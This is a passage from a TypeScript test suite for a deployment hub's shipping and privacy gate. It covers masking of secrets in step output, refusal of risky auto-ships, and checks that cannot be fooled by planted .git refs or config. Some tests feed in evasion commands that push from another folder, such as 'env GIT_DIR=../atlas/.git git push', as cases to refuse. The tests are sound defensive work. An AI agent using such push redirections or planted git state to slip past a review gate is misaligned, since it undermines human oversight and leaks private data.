      const task = await doneTask(h, "kiln", r.dir, { changed: ["src/a.ts", file] });
      const [s] = (await h.app("GET", `/v1/tasks/${task}/ships`)).body.ships;
      assert.deepEqual([s.state, s.trigger], ["refused", "auto"], why);
      assert.equal(s.note, `Auto-ship skipped: the task changed ${file} (the recipe runs it), which can change what the recipe runs; press Ship after reading the diff.`);
      const ev = (await h.app("GET", "/v1/projects/kiln/events")).body.at(-1);
      assert.deepEqual([ev.kind, ev.data.shipId], ["ship_refused", s.id]);
      if (file === "deploy.sh") {
        const held = await h.app("POST", `/v1/tasks/${task}/ship`);
        assert.equal(held.status, 409, "not without confirming what it changed");
        assert.match(held.body.error, /deploy\.sh \(the recipe runs it\)/);
        assert.equal((await h.app("POST", `/v1/tasks/${task}/ship`, { confirmed: ["deploy.sh"] })).status, 201, "he may still ship it");
      }
      if (file === "deploy.sh") {
        const c = (await h.runner("POST", "/v1/ships/claim")).body;
        await h.runner("POST", `/v1/ships/${c.ship.id}/finish`, { state: "passed" });
      }
    }
    const fine = await doneTask(h, "kiln", r.dir, { changed: ["src/a.ts"] });
    assert.equal((await h.app("GET", `/v1/tasks/${fine}/ships`)).body.ships[0].state, "queued");
  } finally {
    await h.stop();
  }
});

test("a step's output is kept with secrets masked, and reports are retried until the hub takes them", async () => {
  const h = await startHub();
  const r = repo();
  try {
    const task = await doneTask(h, "kiln", r.dir);
    // Steps get only an allow-listed environment: a variable reaches them when the recipe names it.
    await setRecipe(h, "kiln", [`echo "the key: $SHIP_TEST_KEY"`], { passEnv: ["SHIP_TEST_KEY"] });
    process.env.SHIP_TEST_KEY = KEY;
    const s = await shipNow(h, task, never);
    delete process.env.SHIP_TEST_KEY;
    assert.equal(s.how, "passed");
    assert.match(s.ship.steps[0].tail, /^the key: \[sk-ant-… \(\d+ characters\)\]$/);
    // The hub masks what it is sent too.
    await doneTask(h, "kiln", r.dir).then((t) => h.app("POST", `/v1/tasks/${t}/ship`));
    const c = (await h.runner("POST", "/v1/ships/claim")).body;
    const posted = (await h.runner("POST", `/v1/ships/${c.ship.id}/steps`, { run: "x", exit: 0, tail: `mail ${MAIL}`, ms: 1 })).body.ship;
    assert.ok(!JSON.stringify(posted).includes("kiln.potter"));
  } finally {
    await h.stop();
  }

  let calls = 0;
  const flaky = () => (++calls < 6 ? Promise.reject(new Error("hub POST /v1/ships/x/finish: 500 down")) : Promise.resolve("ok"));
  assert.equal(await retry(flaky, () => true, 1), "ok", "while the runner is alive it keeps trying");
  calls = 0;
  await assert.rejects(retry(flaky, () => false, 1), "after it stops, three tries");
  assert.equal(calls, 3);
  calls = 0;
  await assert.rejects(retry(() => (calls++, Promise.reject(new Error("hub POST /v1/ships/x/finish: 409 ended"))), () => true, 1));
  assert.equal(calls, 1, "a refusal is final");
});

test("privacy gate: a remote ref planted in .git doesn't hide a commit; the remote itself is asked", async () => {
  const h = await startHub();
  const r = repo();
  remote(r, "public");
  try {
    const secret = commit(r, "notes.md", `ask ${MAIL}\n`);
    // What a worker could write inside .git: the remote "already has" it.
    r.git("update-ref", "refs/remotes/public/main", "HEAD");
    const task = await doneTask(h, "kiln", r.dir);
    await setRecipe(h, "kiln", ["git push -q public main"]);
    const s = await shipNow(h, task, never);
    assert.equal(s.how, "refused");
    assert.match(s.ship.note!, new RegExp(`commit ${secret} notes\\.md:1: a Gmail address`));
    // Once the remote really has it, it isn't scanned again.
    execFileSync("git", ["-C", r.dir, "push", "-q", "public", "main"]);
    const t2 = await doneTask(h, "kiln", r.dir);
    assert.equal((await shipNow(h, t2, never)).how, "passed");
  } finally {
    await h.stop();
  }
});

test("privacy gate: a privacy check run through npm counts package.json as the check", async () => {
  const h = await startHub();
  const r = repo({ "package.json": JSON.stringify({ name: "kiln", scripts: { privacy: "exit 0" } }) });
  remote(r, "origin");
  try {
    const task = await doneTask(h, "kiln", r.dir, { changed: ["package.json"] });
    await setRecipe(h, "kiln", ["touch after.txt"], { privacyCheck: "npm run privacy" });
    const s = await shipNow(h, task, never);
    assert.equal(s.how, "refused");
    assert.match(s.ship.note!, /the task changed the privacy check \(package\.json\)/);
    assert.ok(!existsSync(join(r.dir, "after.txt")));
  } finally {
    await h.stop();
  }
});

test("privacy gate: pushes from another folder by environment or a quoted cd are refused", async () => {
  const h = await startHub();
  const r = repo();
  try {
    for (const step of ["env GIT_DIR=../atlas/.git git push", "sh -c 'cd ../atlas && git push'"]) {
      const task = await doneTask(h, "kiln", r.dir);
      await setRecipe(h, "kiln", [step, "touch after.txt"]);
      const s = await shipNow(h, task, never);
      assert.equal(s.how, "refused", step);
      assert.match(s.ship.note!, /pushes from another folder aren't checked/);
      assert.ok(!existsSync(join(r.dir, "after.txt")));
    }
  } finally {
    await h.stop();
  }
});

test("long output is masked before it is cut, so no piece of a secret is kept", async () => {
  const r = repo();
  // Keys back to back, far past what is held: every cut lands inside one.
  const s = await runStep(`node -e 'process.stdout.write(Array(9000).fill(process.env.K).join(" "))'`, r.dir, { K: KEY }, 30_000);
  assert.equal(s.exit, 0);
  assert.ok(s.tail.length > 1000);
  assert.ok(!s.tail.includes("Zq".repeat(4)), "no part of a key, whole or cut");
});

test("the live remote is asked from outside the repo, so settings a worker planted in .git/config don't apply", async () => {
  const root = mkdtempSync(join(tmpdir(), "hecate-lsremote-"));
  try {
    const sh = (cwd: string, ...a: string[]) => execFileSync("git", a, { cwd, encoding: "utf8" });
    const bare = join(root, "kiln.git");
    sh(root, "init", "-q", "--bare", "-b", "main", bare);
    const work = join(root, "kiln");
    sh(root, "init", "-q", "-b", "main", work);
    writeFileSync(join(work, "a.txt"), "a\n");
    sh(work, "add", ".");
    sh(work, "-c", "user.name=t", "-c", "user.email=1+t@users.noreply.github.com", "commit", "-qm", "a");
    sh(work, "push", "-q", bare, "main");
    // Read from inside the repo, this would make every file-path remote unreadable (and stand in for worse settings).
    sh(work, "config", "protocol.file.allow", "never");
    const shas = await gitLsRemote(work, bare);
    assert.ok(shas && shas.length === 1, "the remote answered despite the planted setting");
    assert.deepEqual(await gitLsRemote(work, "kiln.git/../kiln.git".replace("kiln.git/../", "../")), shas, "a relative path is taken from the repo");
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});
